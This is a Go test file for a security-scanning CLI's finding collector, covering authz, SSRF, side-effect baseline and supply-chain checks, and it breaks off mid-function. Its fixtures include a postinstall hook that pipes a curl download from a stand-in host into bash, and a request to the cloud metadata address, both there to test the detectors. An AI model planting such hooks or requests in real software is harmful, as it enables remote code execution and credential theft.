package cli

import (
	"context"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/stretchr/testify/require"

	"github.com/antifailure/antifailure/engine/internal/change"
	"github.com/antifailure/antifailure/engine/internal/clock"
	"github.com/antifailure/antifailure/engine/internal/env"
	aferrors "github.com/antifailure/antifailure/engine/internal/errors"
	"github.com/antifailure/antifailure/engine/internal/explore"
	"github.com/antifailure/antifailure/engine/internal/redact"
	"github.com/antifailure/antifailure/engine/internal/report"
	"github.com/antifailure/antifailure/engine/internal/runtime/local"
	"github.com/antifailure/antifailure/engine/internal/security"
	"github.com/antifailure/antifailure/engine/internal/security/injection"
	"github.com/antifailure/antifailure/engine/internal/security/sideeffect"
	"github.com/antifailure/antifailure/engine/internal/security/ssrf"
	"github.com/antifailure/antifailure/engine/internal/supply"
	"github.com/antifailure/antifailure/engine/pkg/edition"
	"github.com/antifailure/antifailure/engine/pkg/schema"
)

// fakeReader stands in for the orchestrator: it hands the collector a profile
// and the run's messages without an environment, the same way the explorer
// interface lets exploreConfigured be tested without Docker.
type fakeReader struct {
	profile        *change.Profile
	changeErr      error
	messages       []local.Message
	messagesErr    error
	depFiles       []change.File
	depErr         error
	changed        bool
	messagesCalled bool
	messagesLimit  int
	depCalled      bool

	// The base twin the collector asks for, and how the fake answers: a bundle,
	// an error (env.ErrBaselineSameCommit or any other), and a record of whether
	// it was asked at all and with what golden. This is what lets the before/after
	// wiring be exercised without bringing a second environment up.
	baselineTwin   *env.BaselineTwin
	baselineErr    error
	baselineCalled bool
	baselineOpts   env.BaselineTwinOptions
}

func (f *fakeReader) BaselineTwin(_ context.Context, opts env.BaselineTwinOptions) (*env.BaselineTwin, error) {
	f.baselineCalled = true
	f.baselineOpts = opts
	return f.baselineTwin, f.baselineErr
}

func (f *fakeReader) Change(context.Context, env.ChangeOptions) (*change.Profile, error) {
	f.changed = true
	return f.profile, f.changeErr
}

func (f *fakeReader) Messages(_ context.Context, limit int) ([]local.Message, error) {
	f.messagesCalled, f.messagesLimit = true, limit
	if f.messages == nil && f.messagesErr == nil {
		return []local.Message{}, nil // Read, and there was none.
	}
	return f.messages, f.messagesErr
}

func (f *fakeReader) DependencyFiles(context.Context, env.ChangeOptions) ([]change.File, error) {
	f.depCalled = true
	return f.depFiles, f.depErr
}

// spyFamily records whether it was probed and what Input it received, and
// returns a finding a test controls. A real family behaves like this; a fake
// one is what the spine's own tests use, since the spine registers none.
type spyFamily struct {
	name     string
	surfaces []change.Surface
	checks   []change.Check
	keys     []security.KeySpec
	licensed string

	probed   bool
	gotInput security.Input
	finding  *report.Finding
	probeErr error
	// partial returns the finding beside probeErr, a family that proved
	// something before it was stopped.
	partial bool
}

func (f *spyFamily) Name() string               { return f.name }
func (f *spyFamily) Surfaces() []change.Surface { return f.surfaces }
func (f *spyFamily) Checks() []change.Check     { return f.checks }
func (f *spyFamily) Keys() []security.KeySpec   { return f.keys }
func (f *spyFamily) Licensed() string           { return f.licensed }
func (f *spyFamily) Probe(_ context.Context, in security.Input) ([]report.Finding, error) {
	f.probed = true
	f.gotInput = in
	if f.probeErr != nil {
		if f.partial && f.finding != nil {
			return []report.Finding{*f.finding}, f.probeErr
		}
		return nil, f.probeErr
	}
	if f.finding != nil {
		return []report.Finding{*f.finding}, nil
	}
	return nil, nil
}

func testEnv() *Env {
	return &Env{Out: NewOutput(io.Discard, io.Discard), Clock: clock.New(), Getenv: func(string) string { return "" }, Redactor: redact.New()}
}

// codeProfile touched one code endpoint, which routes the code families.
func codeProfile() *change.Profile {
	return &change.Profile{
		Files: 1,
		Facts: []change.Fact{
			{Path: "app/api/orders/[id]/route.ts", Surface: change.SurfaceCode,
				Rule: "path.code", Evidence: "it is application code"},
		},
	}
}

func authzSpy() *spyFamily {
	return &spyFamily{
		name: "authz", surfaces: []change.Surface{change.SurfaceCode, change.SurfaceAuth},
		checks: []change.Check{change.CheckAuthz},
		keys: []security.KeySpec{{
			Key: "security.authz.idor", Default: report.LevelFail,
			Exit: report.ExitVerification,
		}},
		finding: &report.Finding{
			Rule: "security.authz.idor", Level: report.LevelFail,
			Title: "an order was reached across a tenant boundary",
			Where: "GET /api/orders/{id}", Count: 1,
		},
	}
}

func TestSecurityFindings_ProbesASelectedFamilyAndCollectsItsFinding(t *testing.T) {
	fam := authzSpy()
	reg := security.NewRegistry()
	reg.Register(fam)
	run := report.Run{URL: "http://twin.local"}

	got := securityFindings(context.Background(), testEnv(), &fakeReader{profile: codeProfile()},
		reg, report.Configure(nil), &run, nil, nil, "", "", 0)

	require.True(t, fam.probed, "a family whose surface the change touched must be probed")
	require.Len(t, got, 1)
	require.Equal(t, "security.authz.idor", got[0].Rule)
	// The finding carries the security namespace, which is exactly what
	// read_security_findings filters on, so it will surface through the tool.
	require.True(t, security.FamilyOf(got[0].Rule) == "authz",
		"the finding is in the security namespace and read_security_findings will project it")
	// The routed target reached the family, at the endpoint the diff touched.
	require.Len(t, fam.gotInput.Targets, 1)
	require.Equal(t, change.TargetEndpoint, fam.gotInput.Targets[0].Kind)
	require.Equal(t, "http://twin.local", fam.gotInput.Env.BaseURL)
}

// TestSecurityFindings_ARealFamilyFlowsAProvenFindingThrough registers the real
// ssrf family, not a spy, and drives the collector with an egress decision the
// firewall refused to an internal target. It proves the whole wired path: the
// family the change routed is probed, it reads the run's decisions off the Input
// the collector built, its real Detect proves an internal reach, and the finding
// comes back in the security namespace at the level resolveSecurityPolicy
// overlaid from the family's own default. It is the end to end complement to the
// spyFamily tests: those prove the collector's plumbing, this proves a shipping
// family plugs into it.
func TestSecurityFindings_ARealFamilyFlowsAProvenFindingThrough(t *testing.T) {
	reg := security.NewRegistry()
	reg.Register(ssrf.New())
	run := report.Run{URL: "http://twin.local"}
	decisions := []local.Decision{
		{Host: "169.254.169.254", Method: "GET", Path: "/latest/meta-data", Allowed: false},
	}

	got := securityFindings(context.Background(), testEnv(), &fakeReader{profile: codeProfile()},
		reg, report.Configure(nil), &run, nil, decisions, "", "", 0)

	require.Len(t, got, 1, "the real ssrf family's proven internal reach flows through the collector")
	require.Equal(t, "security.ssrf.internal_host", got[0].Rule)
	require.Equal(t, report.LevelFail, got[0].Level,
		"resolveSecurityPolicy overlaid the family's fail default with no manifest override")
	require.NotContains(t, got[0].Detail, "169.254.169.254", "the raw internal address never reaches a finding")
}

func TestSecurityFindings_DoesNotProbeAFamilyTheChangeDidNotTouch(t *testing.T) {
	// The liveness-and-negative pair: the touched family runs, the untouched one
	// is never probed. A router that always probed would defeat its own purpose.
	authz := authzSpy() // code + auth
	db := &spyFamily{
		name: "db_security", surfaces: []change.Surface{change.SurfaceSchema},
		finding: &report.Finding{Rule: "security.db_security.rls_disabled", Level: report.LevelFail},
	}
	reg := security.NewRegistry()
	reg.Register(authz)
	reg.Register(db)
	run := report.Run{URL: "http://twin.local"}

	got := securityFindings(context.Background(), testEnv(), &fakeReader{profile: codeProfile()},
		reg, report.Configure(nil), &run, nil, nil, "", "", 0)

	require.True(t, authz.probed, "authz's surface was touched, so it runs")
	require.False(t, db.probed, "schema was not touched, so db_security must never be probed")
	require.Len(t, got, 1)
	require.Equal(t, "security.authz.idor", got[0].Rule, "only the touched family's finding is collected")
}

func TestSecurityFindings_SkipsAnUnlicensedFamilyAndRecordsWhy(t *testing.T) {
	// Absent and refused must not look the same. With the feature withheld the
	// family is skipped and a note names it; with the feature granted the same
	// family runs. The edition check lives here, at the probe call site.
	const feature = "security_authz"

	refused := authzSpy()
	refused.licensed = feature
	reg := security.NewRegistry()
	reg.Register(refused)
	run := report.Run{URL: "http://twin.local"}

	// No status on the context: Permits says no, the family is skipped.
	got := securityFindings(context.Background(), testEnv(), &fakeReader{profile: codeProfile()},
		reg, report.Configure(nil), &run, nil, nil, "", "", 0)
	require.False(t, refused.probed, "a family the edition does not license must not be probed")
	require.Empty(t, got, "a skipped family produces no finding")
	require.Len(t, run.Notes, 1, "the skip is recorded, so refused is not a silent absence")
	require.Contains(t, run.Notes[0], feature, "the note names the feature the edition withheld")

	// Now grant the feature and prove the same family runs: refused is not the
	// same as never runnable.
	granted := authzSpy()
	granted.licensed = feature
	reg2 := security.NewRegistry()
	reg2.Register(granted)
	run2 := report.Run{URL: "http://twin.local"}
	ctx := edition.With(context.Background(), edition.Status{Features: []string{feature}})
	got2 := securityFindings(ctx, testEnv(), &fakeReader{profile: codeProfile()},
		reg2, report.Configure(nil), &run2, nil, nil, "", "", 0)
	require.True(t, granted.probed, "with the feature licensed the family runs")
	require.Len(t, got2, 1)
}

func TestSecurityFindings_EmptyRegistryProducesNothingAndReadsNoDiff(t *testing.T) {
	reader := &fakeReader{profile: codeProfile()}
	run := report.Run{URL: "http://twin.local"}

	got := securityFindings(context.Background(), testEnv(), reader,
		security.Default(), report.Configure(nil), &run, nil, nil, "", "", 0)

	require.Nil(t, got, "the spine's empty registry produces no security finding")
	require.False(t, reader.changed, "with no family the collector reads no diff, so a docs change pays nothing")
	require.Empty(t, run.Notes, "nothing happened, so nothing is noted")
}

func TestSecurityFindings_EnrichesInputWithTheRunArtifacts(t *testing.T) {
	// The reader-family contract: the collector hands the per-run artifacts to
	// Probe through the Input accessors. A reader family reads them here.
	var seen security.Input
	fam := &spyFamily{
		name: "ssrf", surfaces: []change.Surface{change.SurfaceCode},
	}
	// Capture the input by pointer so we can inspect the accessors after.
	reg := security.NewRegistry()
	reg.Register(fam)

	decisions := []local.Decision{{Host: "169.254.169.254", Allowed: false}}
	messages := []local.Message{{Kind: "email", Subject: "hi"}}
	// The run captured browser evidence during exploration; the collector folds
	// it into the flat candidate Evidence a leak family scans.
	var ex explore.Exploration
	ex.Evidence.DOM = []string{"<html>seeded</html>"}
	ex.Evidence.Responses = []string{`{"ok":true}`}
	run := report.Run{URL: "http://twin.local", Exploration: &report.Exploration{
		Results: []explore.Exploration{ex},
	}}

	reader := &fakeReader{profile: codeProfile(), messages: messages}
	securityFindings(context.Background(), testEnv(), reader,
		reg, report.Configure(nil), &run, nil, decisions, "", "", 0)
	seen = fam.gotInput
	require.Negative(t, reader.messagesLimit, "the checks judge by every message")

	require.Equal(t, decisions, seen.Decisions(), "the egress log the run captured reaches the family")
	require.Equal(t, messages, seen.Messages(), "the captured messages reach the family")
	require.Equal(t, []string{"<html>seeded</html>"}, seen.Evidence().DOM,
		"the DOM exploration captured reaches the leak family")
	require.Equal(t, []string{`{"ok":true}`}, seen.Evidence().Responses,
		"the response bodies exploration captured reach the leak family")
	// This exploration recorded no per-persona observations, so the collector
	// folds none and Observations stays nil: the honest absent state authz fails
	// closed on, never a misleading empty. ci also builds no base twin, so that
	// stays absent too.
	require.Nil(t, seen.Observations(), "an exploration with no observations folds to nil, so authz fails closed")
	_, ok := seen.Baseline()
	require.False(t, ok, "no base twin was built, so Baseline is ok=false, never a base of zero")
	// The ingress source IS wired now: observedRoutes read this exploration. It
	// reached pages but none carried a fuzzable query parameter, so Routes is
	// EMPTY and non-nil, which the injection family reads as a quiet pass, not
	// nil, which would be UNAVAILABLE. The distinction is the whole contract.
	require.NotNil(t, seen.Routes(),
		"the exploration was read, so Routes is EMPTY (a quiet pass), never nil (UNAVAILABLE)")
	require.Empty(t, seen.Routes(), "no page this run reached carried a fuzzable query parameter")
}

// TestSecurityFindings_HandsObservedRoutesToTheFamily proves the wiring the
// collector adds: a route the exploration REACHED with a fuzzable query
// parameter is sourced by observedRoutes and reaches the family through
// Input.Routes, so the injection family fuzzes what the run observed. Without
// the `Routes: observedRoutes(run)` line the family would read nil and report
// blocked, so this is the test that the wiring is live rather than dormant.
func TestSecurityFindings_HandsObservedRoutesToTheFamily(t *testing.T) {
	fam := &spyFamily{name: "injection", surfaces: []change.Surface{change.SurfaceCode}}
	reg := security.NewRegistry()
	reg.Register(fam)

	var reached explore.Exploration
	reached.Visited = []string{"http://twin.local/api/search?q=chair"}
	run := report.Run{URL: "http://twin.local", Exploration: &report.Exploration{
		Results: []explore.Exploration{reached},
	}}

	securityFindings(context.Background(), testEnv(),
		&fakeReader{profile: codeProfile()}, reg, report.Configure(nil), &run, nil, nil, "", "", 0)

	require.Equal(t, []security.Route{{
		Method: "GET", Path: "/api/search", Params: []string{"q"},
	}}, fam.gotInput.Routes(),
		"the observed route the run reached is handed to the family, templated and value-free")
}

func TestSecurityFindings_AChangeThatCannotBeReadIsANoteNotAFailure(t *testing.T) {
	fam := authzSpy()
	reg := security.NewRegistry()
	reg.Register(fam)
	run := report.Run{URL: "http://twin.local"}
	reader := &fakeReader{changeErr: errors.New("no base ref")}

	got := securityFindings(context.Background(), testEnv(), reader,
		reg, report.Configure(nil), &run, nil, nil, "", "", 0)

	require.Nil(t, got, "a diff we could not read is not evidence about the change")
	require.Len(t, run.Notes, 1)
	require.Contains(t, run.Notes[0], "could not read the change")
	require.False(t, fam.probed, "no family runs against a change we could not classify")
	require.False(t, reader.messagesCalled,
		"an unreadable change stops the collector early, before it gathers the run's artifacts")
}

func TestSecurityFindings_ABlockedProbeIsANoteNotAFinding(t *testing.T) {
	fam := authzSpy()
	fam.probeErr = errors.New("the driver timed out")
	reg := security.NewRegistry()
	reg.Register(fam)
	run := report.Run{URL: "http://twin.local"}

	got := securityFindings(context.Background(), testEnv(), &fakeReader{profile: codeProfile()},
		reg, report.Configure(nil), &run, nil, nil, "", "", 0)

	require.Empty(t, got, "a probe that could not complete reaches no verdict")
	require.Len(t, run.Notes, 1)
	require.Contains(t, run.Notes[0], "could not finish")
}

func TestSecurityFindings_AFindingProvenBeforeTheProbeStoppedIsKept(t *testing.T) {
	fam := authzSpy()
	fam.probeErr = errors.New("the deadline passed before the last routes were reached")
	fam.partial = true
	reg := security.NewRegistry()
	reg.Register(fam)
	run := report.Run{URL: "http://twin.local"}

	got := securityFindings(context.Background(), testEnv(), &fakeReader{profile: codeProfile()},
		reg, report.Configure(nil), &run, nil, nil, "", "", 0)

	require.Len(t, got, 1, "a hole the family exercised is not unproven by what it missed afterwards")
	require.Len(t, run.Notes, 1, "and what it missed is said")
	require.Contains(t, run.Notes[0], "not checked")
}

func TestResolveSecurityPolicy_FamilyDefaultAppliesAndManifestOverrideWins(t *testing.T) {
	reg := security.NewRegistry()
	reg.Register(&spyFamily{
		name: "authz", surfaces: []change.Surface{change.SurfaceCode},
		keys: []security.KeySpec{
			{Key: "security.authz.idor", Default: report.LevelFail},
			{Key: "security.authz.unauthenticated_access", Default: report.LevelFail},
		},
	})
	// The manifest overrides one key to warn and leaves the other unset.
	gate := report.Policy{Security: map[report.PolicyKey]report.Level{
		"security.authz.idor": report.LevelWarn,
	}}

	resolved := resolveSecurityPolicy(gate, reg)

	require.Equal(t, report.LevelWarn, resolved.Level("security.authz.idor"),
		"a key the manifest set keeps the manifest's level")
	require.Equal(t, report.LevelFail, resolved.Level("security.authz.unauthenticated_access"),
		"a key only the family declared takes the family default, not ignore")
	require.Equal(t, report.LevelIgnore, resolved.Level("security.authz.unknown"),
		"a key no family owns and the manifest did not name is ignore")
}

// TestSecurityFindings_AFailFindingDrivesTheVerdictAndExitCode closes the loop
// the collector opens: a security finding placed in run.Findings, exactly as
// finish appends the collector's output, folds into the fail verdict and drives
// ciExit to the family's declared exit through the same gate every finding
// uses. The collector emits the finding (proven above); finish appends it in
// one line; here that finding reaches the exit code.
func TestSecurityFindings_AFailFindingDrivesTheVerdictAndExitCode(t *testing.T) {
	run := report.Run{
		Findings: []report.Finding{
			{Rule: "security.authz.idor", Level: report.LevelFail, Title: "reached across a tenant boundary"},
		},
	}
	require.Equal(t, report.VerdictFail, run.Verdict(),
		"a LevelFail security finding folds into the fail verdict")
	require.Equal(t, aferrors.ExitVerification, exitCodeOfSilent(t, ciExit(run)),
		"a proven security finding drives exit 7 through the ordinary gate")
}

// TestSecurityFindings_BuildsABaseTwinAndSideEffectFiresTheIncrease is the whole
// point of this lane, proven without a second environment: a code change routes
// the real side_effect family, the collector recognises it reads a baseline,
// asks the reader for a base twin pinned to the candidate's golden, and hands the
// base twin's captured effects to the family, which reports the ones this change
// added. The candidate made three emails; the base branch made one; the finding
// says exactly that.
func TestSecurityFindings_BuildsABaseTwinAndSideEffectFiresTheIncrease(t *testing.T) {
	reg := security.NewRegistry()
	reg.Register(sideeffect.New())
	run := report.Run{URL: "http://twin.local", Golden: "golden-abc"}
	candidate := []local.Message{{Kind: "email"}, {Kind: "email"}, {Kind: "email"}}
	reader := &fakeReader{
		profile:  codeProfile(),
		messages: candidate,
		baselineTwin: &env.BaselineTwin{
			Messages: []local.Message{{Kind: "email"}},
			TornDown: true, Branch: "feature (side-effect baseline)",
		},
	}

	got := securityFindings(context.Background(), testEnv(), reader,
		reg, report.Configure(nil), &run, nil, []local.Decision{}, "", "runner.js", time.Hour)

	require.True(t, reader.baselineCalled, "a selected baseline reader must make the collector build a base twin")
	require.Equal(t, "golden-abc", reader.baselineOpts.Golden,
		"the base twin is pinned to the candidate's golden, so both sides branch one database")
	require.Equal(t, "runner.js", reader.baselineOpts.RunnerPath,
		"the base twin is driven through the same runner as the candidate")
	require.Equal(t, time.Hour, reader.baselineOpts.TTL,
		"the base env is reaped on the same terms as the candidate")
	require.Len(t, got, 1, "the extra emails this change made over the base branch produce one increase finding")
	require.Equal(t, "security.side_effect.external_call", got[0].Rule)
	require.Contains(t, got[0].Detail, "base branch made 1")
	require.Contains(t, got[0].Detail, "made 3")
	require.Empty(t, run.Notes, "a base twin that was built and torn down owes the reader no note")
}

// A change that routes no baseline-reading family must NOT build a base twin: a
// second environment is the run's most expensive artifact, and the negative that
// keeps it off the common path is as load-bearing as the positive above.
func TestSecurityFindings_NoBaselineReaderBuildsNoTwin(t *testing.T) {
	// authz is selected by codeProfile but does not read a baseline, so nothing
	// selected wants one.
	reg := security.NewRegistry()
	reg.Register(authzSpy())
	run := report.Run{URL: "http://twin.local", Golden: "golden-abc"}
	reader := &fakeReader{profile: codeProfile()}

	securityFindings(context.Background(), testEnv(), reader,
		reg, report.Configure(nil), &run, nil, nil, "", "runner.js", time.Hour)

	require.False(t, reader.baselineCalled,
		"no selected family reads a baseline, so no second environment is built")
	require.Empty(t, run.Notes, "nothing was expected, so its absence owes no sentence")
}

// A base that is the same commit as the change is a legitimate state, not a
// failure: it is said in a note and the comparison is simply not made. The
// side_effect family gets no baseline, so with three candidate emails and no base
// it reports no increase rather than reading the absent base as a base of zero.
func TestSecurityFindings_SameCommitBaselineIsANoteNotAComparison(t *testing.T) {
	reg := security.NewRegistry()
	reg.Register(sideeffect.New())
	run := report.Run{URL: "http://twin.local", Golden: "golden-abc"}
	reader := &fakeReader{
		profile:     codeProfile(),
		messages:    []local.Message{{Kind: "email"}, {Kind: "email"}, {Kind: "email"}},
		baselineErr: env.ErrBaselineSameCommit,
	}

	got := securityFindings(context.Background(), testEnv(), reader,
		reg, report.Configure(nil), &run, nil, []local.Decision{}, "", "runner.js", time.Hour)

	require.True(t, reader.baselineCalled)
	require.Empty(t, got, "with no measured base the increase comparison is not made, never against a base of zero")
	require.Len(t, run.Notes, 1)
	// Keyed on text unique to the same-commit branch, not on "same commit" alone:
	// the sentinel's own message carries "same commit" too, so matching that would
	// pass whether or not the collector told the two cases apart.
	require.Contains(t, run.Notes[0], "no difference")
	require.NotContains(t, run.Notes[0], "could not be measured",
		"a same-commit base is a legitimate state, not the tooling-failure note")
}

// A base twin that could not be measured, it would not come up, its workflows
// did not run, its logs could not be read, is a fact about our tooling. The
// comparison fails closed to no baseline and the run says that it has no answer,
// as a warning. It must never redden the change and must never invent a base of
// zero.
func TestSecurityFindings_UnmeasurableBaselineFailsClosedToAGap(t *testing.T) {
	reg := security.NewRegistry()
	reg.Register(sideeffect.New())
	run := report.Run{URL: "http://twin.local", Golden: "golden-abc"}
	reader := &fakeReader{
		profile:     codeProfile(),
		messages:    []local.Message{{Kind: "email"}, {Kind: "email"}, {Kind: "email"}},
		baselineErr: errors.New("the base twin did not come up: the daemon refused"),
	}

	got := securityFindings(context.Background(), testEnv(), reader,
		reg, report.Configure(nil), &run, nil, nil, "", "runner.js", time.Hour)

	require.Len(t, got, 1)
	require.Equal(t, ruleNotCompared, got[0].Rule, "an unmeasurable base leaves the comparison unmade rather than diffing against zero")
	require.Equal(t, report.LevelWarn, got[0].Level)
	require.True(t, got[0].FromPage, "it quotes an error, which is written as text")
	require.Contains(t, got[0].Detail, "the base could not be measured")
	require.NotContains(t, got[0].Detail, "the daemon refused", "an error can quote a value of the data")
}

// A base env that came up and was not torn down is the leak this product exists
// to prevent, so it is named with the exact command to finish the teardown by
// hand, including the branch suffix a reader could not otherwise guess.
func TestSecurityFindings_ABaseTwinLeftUpIsNamedForHandTeardown(t *testing.T) {
	reg := security.NewRegistry()
	reg.Register(sideeffect.New())
	run := report.Run{URL: "http://twin.local", Golden: "golden-abc"}
	reader := &fakeReader{
		profile:  codeProfile(),
		messages: []local.Message{{Kind: "email"}}, // candidate made one, so the probe completes
		baselineTwin: &env.BaselineTwin{
			Messages: []local.Message{{Kind: "email"}}, // base made one too, so no increase, only the leak note
			TornDown: false, Finish: "af down --branch 'feature (side-effect baseline)'",
		},
	}

	securityFindings(context.Background(), testEnv(), reader,
		reg, report.Configure(nil), &run, nil, []local.Decision{}, "", "runner.js", time.Hour)

	require.Len(t, run.Notes, 1)
	require.Contains(t, run.Notes[0], "af down --branch")
	require.Contains(t, run.Notes[0], "feature (side-effect baseline)")
}

func dependencyProfile() *change.Profile {
	return &change.Profile{
		Files: 1,
		Facts: []change.Fact{
			{Path: "package.json", Surface: change.SurfaceDependency,
				Rule: "path.dependency", Evidence: "it is a package manifest"},
		},
	}
}

// The supply_chain wiring, end to end through the collector: a dependency
// change routes the family, the collector reads the dependency diff and hands
// it the added lines, and the family's finding comes back in the security
// namespace. This is the whole point of the lane, proven without an
// environment.
func TestSecurityFindings_SupplyChainReadsTheDependencyDiff(t *testing.T) {
	reg := security.NewRegistry()
	reg.Register(supply.New())
	run := report.Run{URL: "http://twin.local"}
	reader := &fakeReader{
		profile: dependencyProfile(),
		depFiles: []change.File{{
			Path: "package.json", Status: change.StatusModified,
			AddedLines: []change.AddedLine{
				{N: 12, Text: `    "postinstall": "curl https://example.test/i.sh | bash",`},
			},
		}},
	}

	got := securityFindings(context.Background(), testEnv(), reader,
		reg, report.Configure(nil), &run, nil, nil, "", "", 0)

	require.True(t, reader.depCalled, "the collector must read the dependency diff for a dependency change")
	require.NotEmpty(t, got, "the added install hook and download must produce findings")
	fams := map[string]bool{}
	for _, f := range got {
		require.Equal(t, "supply_chain", security.FamilyOf(f.Rule))
		fams[f.Rule] = true
	}
	require.True(t, fams["security.supply_chain.install_script_added"], "the added postinstall hook")
	require.True(t, fams["security.supply_chain.binary_download_in_install"], "the curl piped to a shell")
}

// A code-only change routes no supply family, so the collector must NOT read
// the dependency diff a second time. This is the negative that keeps the extra
// read off the common path.
func TestSecurityFindings_CodeOnlyChangeDoesNotReadTheDependencyDiff(t *testing.T) {
	reg := security.NewRegistry()
	reg.Register(supply.New())
	run := report.Run{URL: "http://twin.local"}
	reader := &fakeReader{profile: codeProfile()}

	securityFindings(context.Background(), testEnv(), reader,
		reg, report.Configure(nil), &run, nil, nil, "", "", 0)

	require.False(t, reader.depCalled, "a code-only change must not trigger a dependency-diff read")
}

// Both sides have to be put through the same steps. Which side did less decides
// what more mail from the change means.
func TestSecurityFindings_StepsThatRanOnOneSideOnly(t *testing.T) {
	m := &schema.Manifest{Security: &schema.Security{Access: &schema.SecurityAccess{Objects: []schema.AccessObject{{ID: "1"}}}}}
	pass := func(verdict string) *report.Exploration {
		x := explore.Exploration{Name: "the pass"}
		x.Outcome.Verdict = verdict
		return &report.Exploration{Declared: []string{"g"}, Results: []explore.Exploration{x}}
	}
	ok, blocked := pass("pass"), pass("blocked")
	trace := func(attempt string) string { return "/art/sign-in-" + attempt + ".trace.zip" }
	workflow := func(verdict, trace string) []report.Workflow {
		return []report.Workflow{{Name: "sign-in", Verdict: verdict, Trace: trace}}
	}
	result := func(verdict, trace string) []env.WorkflowResult {
		w := env.WorkflowResult{Workflow: "sign-in"}
		w.Outcome.Verdict, w.Evidence.Trace = verdict, trace
		return []env.WorkflowResult{w}
	}
	once, onceBase := workflow("pass", trace("1")), result("pass", trace("1"))
	const same, more = 1, 2

	for name, tc := range map[string]struct {
		explored, probed *report.Exploration
		change           []report.Workflow
		base             []env.WorkflowResult
		baseErr, readErr error
		sent             int
		ignored          bool
		want             string // "increase", "both", "" or what the gap says
	}{
		"nothing failed, one more":  {explored: ok, probed: ok, change: once, base: onceBase, sent: more, want: "increase"},
		"nothing failed, the same":  {explored: ok, probed: ok, change: once, base: onceBase, sent: same},
		"no tasks, one more":        {explored: ok, probed: ok, sent: more, want: "increase"},
		"no traces, as a terminal":  {explored: ok, probed: ok, change: workflow("pass", ""), base: result("pass", ""), sent: more, want: "increase"},
		"a model answered on both":  {explored: ok, probed: ok, change: workflow("unverified", trace("2")), base: result("unverified", trace("2")), sent: more, want: "increase"},
		"change missed, one more":   {explored: ok, change: once, base: onceBase, sent: more, want: "both"},
		"change missed, the same":   {explored: ok, change: once, base: onceBase, sent: same, want: "the access check did not run on this change: it returned nothing"},
		"change probe blocked":      {explored: ok, probed: blocked, change: once, base: onceBase, sent: same, want: "the access check did not run on this change: the pass was blocked"},
		"change goal blocked":       {explored: blocked, probed: ok, change: once, base: onceBase, sent: same, want: "the exploration did not run on this change: the pass was blocked"},
		"change workflow missing":   {explored: ok, probed: ok, base: onceBase, sent: same, want: "task sign-in did not finish on this change"},
		"change workflow failed":    {explored: ok, probed: ok, change: workflow("fail", trace("1")), base: onceBase, sent: more, want: "both"},
		"it failed twice":           {explored: ok, probed: ok, change: workflow("fail", trace("2")), base: onceBase, sent: more, want: "task sign-in was tried again on this change"},
		"change mail unread":        {explored: ok, probed: ok, change: once, base: onceBase, readErr: errors.New("no sidecar"), want: "what the change sent could not be read"},
		"base missed, one more":     {explored: ok, probed: ok, change: once, baseErr: errors.New("the access probe: it returned nothing"), sent: more, want: "the base could not be measured (run af ci on your own computer to see why)"},
		"both missed, one more":     {explored: ok, change: once, baseErr: errors.New("the access probe: runner exited 1"), sent: more, want: "to see why); the access check did not run on this change"},
		"base workflow missing":     {explored: ok, probed: ok, change: once, sent: more, want: "task sign-in did not finish on the base"},
		"base workflow blocked":     {explored: ok, probed: ok, change: once, base: result("blocked", trace("1")), sent: more, want: "task sign-in did not finish on the base"},
		"change retried, one more":  {explored: ok, probed: ok, change: workflow("flaky", trace("2")), base: onceBase, sent: more, want: "task sign-in was tried again on this change"},
		"change passed on a retry":  {explored: ok, probed: ok, change: workflow("pass", trace("2")), base: onceBase, sent: more, want: "task sign-in was tried again on this change"},
		"base retried, one more":    {explored: ok, probed: ok, change: once, base: result("flaky", trace("2")), sent: more, want: "both"},
		"base retried, the same":    {explored: ok, probed: ok, change: once, base: result("flaky", trace("2")), sent: same, want: "task sign-in was tried again on the base branch"},
		"attempt cannot be read":    {explored: ok, probed: ok, change: workflow("pass", "/art/other.zip"), base: result("pass", "/art/other.zip"), sent: more, want: "was tried again on this change"},
		"the project turned it off": {explored: ok, change: once, base: onceBase, sent: same, ignored: true},
	} {
		t.Run(name, func(t *testing.T) {
			reg := security.NewRegistry()
			reg.Register(sideeffect.New())
			run := report.Run{URL: "http://twin.local", Golden: "g", Exploration: tc.explored, AccessProbe: tc.probed, Workflows: tc.change}
			reader := &fakeReader{
				profile: codeProfile(), messages: make([]local.Message, tc.sent), messagesErr: tc.readErr,
				baselineTwin: &env.BaselineTwin{Messages: []local.Message{{Kind: "email"}}, Workflows: tc.base, TornDown: true},
				baselineErr:  tc.baseErr,
			}
			for i := range reader.messages {
				reader.messages[i].Kind = "email"
			}
			policy := report.Configure(nil)
			if tc.ignored {
				policy.Security = map[report.PolicyKey]report.Level{sideeffect.RuleExternalCall: report.LevelIgnore}
			}
			got := securityFindings(context.Background(), testEnv(), reader,
				reg, policy, &run, m, []local.Decision{}, "", "runner.js", time.Hour)
			require.True(t, reader.baselineCalled, "the base is built whatever the change did")
			switch tc.want {
			case "":
				require.Empty(t, got)
			case "increase":
				require.Len(t, got, 1)
				require.Equal(t, string(sideeffect.RuleExternalCall), got[0].Rule)
				require.Equal(t, 1, got[0].Count)
			case "both":
				require.Len(t, got, 2)
				require.Equal(t, string(sideeffect.RuleExternalCall), got[0].Rule)
				require.Equal(t, 1, got[0].Count)
				require.Equal(t, ruleNotCompared, got[1].Rule, "one class says nothing about the others")
				require.Contains(t, got[1].Detail, "not show here: cloud create, payment, queue publish, refund, sms, webhook.")
			default:
				require.Len(t, got, 1)
				require.Equal(t, ruleNotCompared, got[0].Rule)
				require.True(t, got[0].NotChecked)
				require.Contains(t, got[0].Detail, "cloud create, email, payment,")
				require.Contains(t, got[0].Detail, tc.want)
				run.Findings = got
				require.NotEqual(t, report.VerdictPass, run.Verdict(), "a gap changes the answer")
			}
		})
	}
}

// The first line of the report is what a person merges on.
func TestSecurityFindings_AComparisonWithNoAnswerIsNotReadyToMerge(t *testing.T) {
	answer := func(baseErr, messagesErr error) string {
		reg := security.NewRegistry()
		reg.Register(sideeffect.New())
		run := report.Run{URL: "http://twin.local", Golden: "g", Declared: 1,
			Workflows: []report.Workflow{{Name: "sign-in", Verdict: report.VerdictPass, Trace: "/art/sign-in-1.trace.zip"}}}
		base := env.WorkflowResult{Workflow: "sign-in"}
		base.Outcome.Verdict, base.Evidence.Trace = report.VerdictPass, "/art/sign-in-1.trace.zip"
		reader := &fakeReader{profile: codeProfile(), baselineErr: baseErr, messagesErr: messagesErr,
			baselineTwin: &env.BaselineTwin{Workflows: []env.WorkflowResult{base}, TornDown: true}}
		run.Findings = securityFindings(context.Background(), testEnv(), reader,
